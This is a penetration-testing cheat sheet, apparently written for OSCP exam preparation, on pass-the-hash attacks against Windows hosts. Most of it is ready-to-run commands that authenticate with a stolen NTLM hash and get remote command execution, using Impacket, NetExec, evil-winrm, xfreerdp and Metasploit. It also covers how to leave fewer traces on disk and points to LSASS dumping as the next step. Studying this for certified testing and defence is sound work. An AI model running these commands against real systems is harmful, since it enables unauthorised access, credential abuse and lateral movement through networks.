# Pass the Hash

## When

You have an **NTLM hash** of a local administrator and want to authenticate with it, without knowing the password.

## Goal

Use the hash to log in over SMB and execute commands on the target.

## How it works

NTLM authentication proves knowledge of the hash, not the password: the client encrypts the server's nonce with the NTLM hash and sends the result. A stolen hash is therefore as good as the password.

```text
Works only with NTLM          # Kerberos needs a ticket, not a hash
Needs SMB reachable (445)     # or WinRM for evil-winrm
Needs local admin on target   # otherwise no remote execution
```

> Pass-the-hash does **not** work against accounts in the **Protected Users** group, and fails if the target requires Kerberos only.

## Prerequisites

```text
1. The account is local Administrator on the target
2. Port 445 reachable (or 5985 for WinRM)
3. ADMIN$ share available          # for psexec/smbexec
4. File and Printer Sharing on     # for psexec/smbexec
```

> `wmiexec` needs only 135 and 445, not `ADMIN$`: it is the most tolerant of the four.

## Attacks

### 1. Impacket (from Kali)

```shell
impacket-wmiexec -hashes :<ntlm> <domain>/<user>@<ip>
impacket-psexec -hashes :<ntlm> <domain>/<user>@<ip>
impacket-smbexec -hashes :<ntlm> <domain>/<user>@<ip>
impacket-atexec -hashes :<ntlm> <domain>/<user>@<ip> "whoami"
```

> The format is `LMHASH:NTHASH`. An empty LM hash (`:<ntlm>`) is the normal case on modern Windows.

| Tool | Leaves on disk | Needs ADMIN$ |
| --- | --- | --- |
| `wmiexec` | nothing | no |
| `atexec` | nothing (scheduled task) | no |
| `smbexec` | nothing (service, no binary) | yes |
| `psexec` | a service binary | yes |

> Start with `wmiexec`: fewer requirements and no file on the target.

### 2. NetExec

```shell
nxc smb <ip> -u <user> -H <ntlm> -d <domain>
nxc smb <ip> -u <user> -H <ntlm> -d <domain> -x "whoami"
nxc winrm <ip> -u <user> -H <ntlm> -d <domain>
```

> `(Pwn3d!)` confirms local admin. `-x` runs cmd, `-X` runs PowerShell.

### 3. smbclient (enumeration only)

```shell
smbclient \\\\<ip>\\<share> -U <user> --pw-nt-hash <ntlm>
```

> `--pw-nt-hash` authenticates with the NTLM hash. Use it to list and download files when you do not need code execution.

### 4. evil-winrm

```shell
evil-winrm -i <ip> -u <user> -H <ntlm>
```

> Interactive PowerShell over WinRM. Needs the user in `Remote Management Users` or local admin, and port 5985 open.

### 5. RDP

```shell
xfreerdp /v:<ip> /u:<user> /pth:<ntlm> /cert:ignore
```

> Needs **Restricted Admin** mode enabled on the target and NLA off. Without it the hash is rejected. See [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RDP|RDP]].

### 6. Metasploit

```text
use exploit/windows/smb/psexec
set SMBUser <user>
set SMBPass <lmhash>:<nthash>
set RHOSTS <ip>
```

> Counts against the one-target Metasploit limit. Prefer Impacket.

## Local account vs domain account

```shell
# domain account
impacket-wmiexec -hashes :<ntlm> <domain>/<user>@<ip>

# local account
impacket-wmiexec -hashes :<ntlm> ./administrator@<ip>
impacket-wmiexec -hashes :<ntlm> administrator@<ip>
```

> For a local account, use `./` or no domain at all. With the wrong form you get `STATUS_LOGON_FAILURE` even with a valid hash.

## Common mistakes

```text
Using the NetNTLMv2 hash          → it is not an NTLM hash, crack it first
Wrong domain format               → try DOMAIN/user, ./user, user
Account not local admin           → authentication works, execution fails
Protected Users group             → pass-the-hash is blocked
Target requires Kerberos          → use overpass-the-hash instead
```

## Next

| Finding | Go to |
| --- | --- |
| Shell on the host | dump LSASS, then move again |
| Need a TGT from the hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/OverPass the Hash\|OverPass the Hash]] |
| Have a ticket instead | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| Need the hash | [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/NTLM/Cracking NTLM\|Cracking NTLM]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/OverPass the Hash|OverPass the Hash]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/Impacket Tools|Impacket Tools]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
